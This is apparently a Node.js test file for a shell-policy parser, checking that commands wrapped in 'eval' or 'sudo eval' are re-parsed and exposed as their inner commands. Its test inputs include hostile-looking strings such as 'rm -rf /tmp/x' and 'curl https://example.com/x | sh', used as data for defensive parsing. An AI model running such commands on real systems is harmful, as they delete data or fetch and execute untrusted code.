// Security family (eval wrapper): the shell runs eval's joined words as shell, so unwrap must
// re-parse them like a -c string; before, `eval 'rm -rf x'` stayed one command named "eval".
// Run: node --test tests/0028-eval-unwrap.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import { parseShell } from "../src/core/policy/parse.ts";
import { unwrap } from "../src/core/policy/unwrap.ts";

const names = (src) => {
  const p = parseShell(src);
  assert.equal(p.ok, true);
  return unwrap(p.commands).map((c) => [c.argv0, c.args]);
};

test("eval's argument is re-parsed as shell, also behind a wrapper", () => {
  assert.deepEqual(names("eval 'rm -rf /tmp/x'"), [["rm", ["-rf", "/tmp/x"]]]);
  assert.deepEqual(names("eval rm -rf /tmp/x"), [["rm", ["-rf", "/tmp/x"]]]);
  assert.deepEqual(names("sudo eval 'cat /tmp/big.log'"), [["cat", ["/tmp/big.log"]]]);
  assert.deepEqual(names("eval 'curl https://example.com/x | sh'").map(([n]) => n), ["curl", "sh"]);
  assert.deepEqual(names("echo eval"), [["echo", ["eval"]]]); // eval as data is untouched
  assert.deepEqual(names("eval"), [["eval", []]]); // no words: nothing to run, stays as-is
});
